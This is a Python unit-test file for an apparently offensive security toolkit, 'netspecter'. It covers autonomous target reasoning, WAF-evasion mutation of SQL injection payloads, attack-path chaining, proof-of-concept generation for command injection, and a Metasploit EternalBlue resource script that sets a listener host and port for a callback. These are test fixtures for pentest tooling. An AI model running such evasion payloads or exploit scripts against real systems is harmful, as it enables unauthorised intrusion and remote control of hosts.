"""
Minimal unit tests for the Autonomous Security Reasoning Engine,
WAF Evasion Mutator, and Attack Path Chaining.
"""

from __future__ import annotations

import pytest

from netspecter.autonomous.decision_engine import DecisionEngine
from netspecter.autonomous.models import TargetContext
from netspecter.core.models import PortFinding, PortStatus, RiskSeverity, ServiceInfo, WebFinding
from netspecter.exploit.chaining import VulnerabilityChainingEngine
from netspecter.waf.mutator import WafPayloadMutator


def test_decision_engine_evaluates_spring_boot_and_web():
    engine = DecisionEngine()
    ctx = TargetContext(raw_target="192.168.1.100", is_ip_input=True)

    # Simulate discovering port 8080 running Spring Boot
    srv = ServiceInfo(port=8080, name="http", product="Spring Boot Framework", version="2.6.0")
    pf = PortFinding(port=8080, status=PortStatus.OPEN, service=srv)
    ctx.open_ports.append(pf)

    # 1. Evaluate open services
    service_decisions = engine.evaluate_open_services(ctx)
    assert any("Spring Boot" in d.action or "8080" in d.trigger for d in service_decisions)
    assert "http://192.168.1.100:8080" in ctx.web_candidates

    # 2. Select targeted templates
    tags = engine.select_vulnerability_templates(ctx)
    assert "spring" in tags or "springboot" in tags or "cve" in tags


def test_waf_payload_mutator_generates_evasions():
    sqli_mutations = WafPayloadMutator.mutate_sqli("UNION SELECT 1,2", profile="cloudflare")
    assert any("/**/" in m for m in sqli_mutations)

    headers = WafPayloadMutator.generate_bypass_headers(profile="cloudflare")
    assert "X-Forwarded-For" in headers
    assert "CF-Connecting-IP" in headers


def test_vulnerability_chaining_correlates_env_and_secrets():
    findings = [
        WebFinding(
            id="f1",
            category="Information Disclosure",
            title="Exposed Environment File (.env)",
            severity=RiskSeverity.CRITICAL,
            endpoint="https://example.com/.env",
        ),
        WebFinding(
            id="f2",
            category="Secret Leak",
            title="[VERIFIED LIVE] Exposed AWS Access Key",
            severity=RiskSeverity.CRITICAL,
            endpoint="https://example.com/app.js",
        ),
    ]

    chains = VulnerabilityChainingEngine.correlate_findings(findings)
    assert len(chains) >= 1
    assert any("Infrastructure Takeover" in c.title or "Secrets" in c.title for c in chains)


def test_poc_generator_and_verifier_dispatch():
    from netspecter.exploit.poc_generator import PocGenerator

    dummy_finding = {
        "title": "Remote Code Execution (Command Injection)",
        "endpoint": "https://target.corp/api/exec",
        "parameter": "cmd",
        "category": "rce",
    }
    poc = PocGenerator.generate_from_finding(dummy_finding, proxy="http://127.0.0.1:8080")

    assert "curl" in poc.curl_command
    assert "-x http://127.0.0.1:8080" in poc.curl_command
    assert "httpx" in poc.python_code
    assert "echo" in poc.payload_used or "NETSPECTER" in poc.payload_used
    assert poc.bash_script != ""
    assert "id: netspecter-" in poc.nuclei_template
    assert "### Vulnerability Reproduction Guide" in poc.markdown_reproduction


def test_metasploit_matcher_and_script_generator():
    from netspecter.exploit.metasploit import MsfMatcher, MsfResourceScriptGenerator

    # 1. Match by CVE
    eb_matches = MsfMatcher.find_by_cve("CVE-2017-0144")
    assert len(eb_matches) >= 1
    assert any("eternalblue" in m.fullname for m in eb_matches)

    # 2. Match by keyword
    log4j_matches = MsfMatcher.search("log4j")
    assert len(log4j_matches) >= 1
    assert any("log4j_header_injection" in m.fullname for m in log4j_matches)

    # 3. Generate resource script
    script = MsfResourceScriptGenerator.generate_script(
        module=eb_matches[0],
        target_host="192.168.1.50",
        target_port=445,
        lhost="10.10.14.5",
        lport=4444,
    )
    assert "use exploit/windows/smb/ms17_010_eternalblue" in script
    assert "set RHOSTS 192.168.1.50" in script
    assert "set LHOST 10.10.14.5" in script
    assert "exploit -j -z" in script


def test_vulnerability_chaining_weaponized_cve():
    from netspecter.exploit.chaining import VulnerabilityChainingEngine

    cve_finding = WebFinding(
        id="cve-find-1",
        title="OpenSSH RegreSSHion RCE Vulnerability (CVE-2024-6387)",
        severity=RiskSeverity.HIGH,
        endpoint="10.0.0.15:22",
        cve_id="CVE-2024-6387",
        is_cisa_kev=True,
        epss_score=0.958,
    )

    chains = VulnerabilityChainingEngine.correlate_findings([cve_finding])
    assert len(chains) >= 1
    cve_chain = next(c for c in chains if "cve-rce" in c.chain_id)
    assert cve_chain.severity == RiskSeverity.CRITICAL
    assert "CVE-2024-6387" in cve_chain.title
    assert "CISA KEV Actively Exploited" in cve_chain.attack_narrative
    assert len(cve_chain.chain_steps) == 2


@pytest.mark.asyncio
async def test_autonomous_orchestrator_threat_intel_pipeline():
    from unittest.mock import AsyncMock, patch

    from netspecter.autonomous.orchestrator import AutonomousOrchestrator
    from netspecter.core.models import HostFinding, PortFinding, PortStatus, ServiceInfo

    decisions_captured = []
    findings_captured = []

    orchestrator = AutonomousOrchestrator(
        on_decision=lambda d: decisions_captured.append(d),
        on_finding=lambda f: findings_captured.append(f),
    )

    # Mock socket and network scan calls to evaluate autonomous reasoning
    mock_host = HostFinding(
        ip="192.168.1.50",
        is_up=True,
        ports=[
            PortFinding(
                port=22,
                status=PortStatus.OPEN,
                service=ServiceInfo(name="ssh", product="OpenSSH", version="8.9p1"),
            )
        ],
    )

    with (
        patch("socket.gethostbyname", return_value="192.168.1.50"),
        patch(
            "netspecter.autonomous.orchestrator.audit_dns_target",
            new=AsyncMock(return_value=(None, [])),
        ),
        patch(
            "netspecter.autonomous.orchestrator.scan_host_ports",
            new=AsyncMock(return_value=mock_host),
        ),
        patch(
            "netspecter.autonomous.orchestrator.audit_waf_target",
            new=AsyncMock(return_value=(AsyncMock(detected=False), [])),
        ),
        patch(
            "netspecter.exploit.verifier.ExploitVerifier.verify_finding",
            new=AsyncMock(return_value=AsyncMock(verified=False)),
        ),
    ):
        ctx, rep = await orchestrator.execute(
            "test-target.corp", active_cloud_audit=False, active_templates=False
        )

        assert rep.target == "test-target.corp"
        # Check that CVEs were correlated autonomously
        assert any(getattr(f, "cve_id", None) == "CVE-2024-6387" for f in rep.all_findings)
        # Check that threat intelligence prioritization was triggered
        assert any(
            "Threat Intelligence Alert" in d.trigger or "threat intelligence" in d.trigger.lower()
            for d in ctx.decisions
        )
        # Check that attack chains were synthesized
        assert len(rep.vulnerability_chains) >= 1
        # Check that autonomous BAS adversary emulation was executed
        assert rep.bas_campaign is not None
        assert rep.bas_campaign.total_techniques > 0
        # Check that machine-executable remediation bundle was synthesized
        assert rep.remediation_bundle is not None
